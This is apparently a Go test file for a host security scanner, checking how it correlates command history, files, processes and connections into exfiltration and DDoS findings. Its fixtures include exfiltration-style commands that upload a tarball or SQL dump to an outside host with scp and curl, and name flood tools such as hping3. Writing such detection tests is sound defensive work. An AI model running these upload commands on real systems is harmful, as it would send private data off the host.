package scan

import (
	"testing"

	"guardian/collector/shared"
	"guardian/model"
)

func TestTrafficCorrelations(t *testing.T) {
	netItem := func(value string, level model.RiskLevel) model.NetReconItem {
		return model.NetReconItem{Kind: "DDoS", Value: value, Detail: "fixture", RiskLevel: level}
	}
	webItem := func(level model.RiskLevel) model.WebLogItem {
		return model.WebLogItem{RiskLevel: level, RiskReasons: []string{shared.WebFloodReasonPrefix + " fixture"}}
	}
	scp := model.CmdHistoryItem{Command: "scp /tmp/snapshot.tar.gz user@archive.example.net:/incoming/"}
	for _, tc := range []struct {
		name     string
		r        model.ScanResult
		category string
		level    model.RiskLevel
	}{
		{name: "empty"},
		{name: "benign", r: model.ScanResult{
			FileTimeline: []model.FileTimelineItem{{Path: "/tmp/download.zip"}},
			CmdHistory: []model.CmdHistoryItem{
				{Command: "scp user@archive.example.net:/download.zip /tmp/"}, {Command: "curl -t 10 https://example.com"},
				{Command: "aws s3 cp s3://backup/data /tmp/"}, {Command: "wrk http://127.0.0.1/"},
				{Command: "echo hping3"}, {Command: "curl -F name=value http://127.0.0.1/"}, {Command: "tar -xf old.tar"},
			},
			NetRecon: []model.NetReconItem{{Kind: "NetStat", Value: "TcpExt:ListenDrops", RiskLevel: model.RiskInfo}},
			WebLogs:  []model.WebLogItem{{RiskLevel: model.RiskHigh, RiskReasons: []string{"generic attack signature"}}},
		}},
		{name: "one upload", r: model.ScanResult{CmdHistory: []model.CmdHistoryItem{scp}}, category: exfilCategory, level: model.RiskMedium},
		{name: "staged database dump", r: model.ScanResult{FileTimeline: []model.FileTimelineItem{{Path: "/dev/shm/customer.sql"}}}, category: exfilCategory, level: model.RiskMedium},
		{name: "archive and matching upload", r: model.ScanResult{
			CmdHistory: []model.CmdHistoryItem{scp}, FileTimeline: []model.FileTimelineItem{{Path: "/tmp/snapshot.tar.gz"}},
		}, category: exfilCategory, level: model.RiskHigh},
		{name: "unrelated untimed archive", r: model.ScanResult{
			CmdHistory: []model.CmdHistoryItem{scp}, FileTimeline: []model.FileTimelineItem{{Path: "/tmp/another.zip"}},
		}, category: exfilCategory, level: model.RiskMedium},
		{name: "nearby but different named files", r: model.ScanResult{
			FileTimeline: []model.FileTimelineItem{{Path: "/tmp/another.zip", ModTime: "2026-01-02 10:00:00"}},
			CmdHistory:   []model.CmdHistoryItem{{Command: scp.Command, Time: "2026-01-02 10:05:00"}},
		}, category: exfilCategory, level: model.RiskMedium},
		{name: "nearby matching named files", r: model.ScanResult{
			FileTimeline: []model.FileTimelineItem{{Path: "/tmp/snapshot.tar.gz", ModTime: "2026-01-02 10:00:00"}},
			CmdHistory:   []model.CmdHistoryItem{{Command: scp.Command, Time: "2026-01-02 10:05:00"}},
		}, category: exfilCategory, level: model.RiskHigh},
		{name: "active uploader", r: model.ScanResult{
			Processes:   []model.ProcessInfo{{PID: 17, Name: "curl", Cmdline: "curl --data-binary @report.sql https://archive.example.net"}},
			Connections: []model.Connection{{PID: 17, RemoteAddr: "8.8.8.8", RemotePort: 443, Status: "ESTABLISHED"}},
		}, category: exfilCategory, level: model.RiskHigh},
		{name: "same connection belongs to a different process", r: model.ScanResult{
			Processes:   []model.ProcessInfo{{PID: 17, Name: "curl", Cmdline: "curl -T report.sql https://archive.example.net"}},
			Connections: []model.Connection{{PID: 18, RemoteAddr: "8.8.8.8", RemotePort: 443, Status: "ESTABLISHED"}},
		}, category: exfilCategory, level: model.RiskMedium},
		{name: "bulk object reads", r: model.ScanResult{
			EventLogs: []model.EventLogItem{{Channel: "AWS CloudTrail", Category: shared.CloudBulkReadCategory}},
		}, category: exfilCategory, level: model.RiskMedium},
		{name: "single victim signal", r: model.ScanResult{NetRecon: []model.NetReconItem{netItem("SYN_RECV", model.RiskMedium)}},
			category: ddosVictimCategory, level: model.RiskMedium},
		{name: "undated L7 and current L4", r: model.ScanResult{NetRecon: []model.NetReconItem{netItem("SYN_RECV", model.RiskMedium)},
			WebLogs: []model.WebLogItem{webItem(model.RiskMedium)}}, category: ddosVictimCategory, level: model.RiskMedium},
		{name: "severe L7 victim", r: model.ScanResult{WebLogs: []model.WebLogItem{webItem(model.RiskHigh)}},
			category: ddosVictimCategory, level: model.RiskHigh},
		{name: "source tool and raw socket", r: model.ScanResult{
			Processes: []model.ProcessInfo{{Name: "hping3"}}, NetRecon: []model.NetReconItem{netItem("raw socket", model.RiskMedium)},
		}, category: ddosSourceCategory, level: model.RiskHigh},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := CollectCorrelations(&tc.r)
			if tc.category == "" {
				if len(got) != 0 {
					t.Fatalf("unexpected conclusions: %+v", got)
				}
				return
			}
			if len(got) != 1 || got[0].Category != tc.category || got[0].RiskLevel != tc.level || got[0].Channel != "correlation" {
				t.Fatalf("want %s %s, got %+v", tc.category, tc.level, got)
			}
			if tc.level == model.RiskHigh && got[0].RiskScore < 80 {
				t.Fatalf("high confidence needs score >= 80, got %+v", got)
			}
		})
	}
}

func TestDDoSCorroborationRequiresCurrentEvidence(t *testing.T) {
	const scanAt = "2026-01-02 10:00:00"
	for _, tc := range []struct {
		name, at string
		want     int
	}{
		{"recent", "2026-01-02 09:58:00", 85},
		{"historical", "2026-01-01 09:58:00", 50},
		{"untimed", "", 50},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := model.ScanResult{ScanTime: scanAt,
				NetRecon: []model.NetReconItem{
					{Kind: "DDoS", Value: "SYN_RECV", RiskLevel: model.RiskMedium},
					{Kind: "DDoS", Value: "SYN_SENT", RiskLevel: model.RiskMedium},
				},
				WebLogs:    []model.WebLogItem{{SampleTime: tc.at, RiskLevel: model.RiskMedium, RiskReasons: []string{shared.WebFloodReasonPrefix + " fixture"}}},
				CmdHistory: []model.CmdHistoryItem{{Command: "hping3", Time: tc.at}},
			}
			got := CollectCorrelations(&r)
			if len(got) != 2 || got[0].Category != ddosVictimCategory || got[1].Category != ddosSourceCategory ||
				got[0].RiskScore != tc.want || got[1].RiskScore != tc.want {
				t.Fatalf("want victim and source score %d, got %+v", tc.want, got)
			}
		})
	}
}

func TestTrafficSourceFanout(t *testing.T) {
	r := model.ScanResult{Processes: []model.ProcessInfo{{Name: "wrk", Cmdline: "wrk https://8.8.8.8/"}}}
	for i := range 256 {
		r.Connections = append(r.Connections, model.Connection{PID: 42, LocalPort: uint32(30000 + i), Status: "ESTABLISHED",
			RemoteAddr: "8.8.8.8", RemotePort: 443})
	}
	if got := CollectCorrelations(&r); len(got) != 1 || got[0].Category != ddosSourceCategory || got[0].RiskLevel != model.RiskHigh {
		t.Fatalf("fanout and load tool: %+v", got)
	}
	r.Processes = nil
	for i := range r.Connections {
		r.Connections[i].LocalPort = 443
	}
	if got := CollectCorrelations(&r); len(got) != 0 {
		t.Fatalf("inbound connections to one local port: %+v", got)
	}
}
